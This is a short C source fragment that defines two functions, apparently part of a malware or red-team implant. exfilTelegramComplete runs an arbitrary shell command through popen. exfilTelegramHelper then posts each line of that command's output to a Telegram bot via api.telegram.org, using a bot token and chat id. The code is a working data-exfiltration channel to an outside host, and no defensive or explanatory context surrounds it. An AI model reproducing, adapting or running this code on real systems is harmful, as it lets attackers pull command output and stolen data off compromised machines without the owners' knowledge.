void exfilTelegramHelper(char *message, char *chatId, char *botToken){
    char *hostname = "api.telegram.org";
    char *portNumber = "443";
    char path[70] = {0};
    snprintf(path, sizeof(path), "bot%s/sendMessage", botToken);

    char *encoded = url_encode(message);
    char parameter[30000] = {0}; 
    snprintf(parameter, sizeof(parameter), "chat_id=%s&text=%s", chatId, encoded);

    POST_HTTPS(hostname, portNumber, path, parameter);
}
#include <stdlib.h>
void exfilTelegramComplete(char *command, char *chatId, char *botToken){
    FILE *fp;
    char buffer[30000] = {0};  

    fp = popen(command, "r");
    if (fp == NULL) {
        perror("popen failed");
        exit(EXIT_FAILURE);
    }

    // Case if the command output is too large
    while(fgets(buffer, sizeof(buffer), fp) != NULL) {
        // Remove newline character if present
        size_t len = strlen(buffer);
        if (len > 0 && buffer[len - 1] == '\n') {
            buffer[len - 1] = '\0';
        }
        exfilTelegramHelper(buffer, chatId, botToken);
    }

    fclose(fp);
}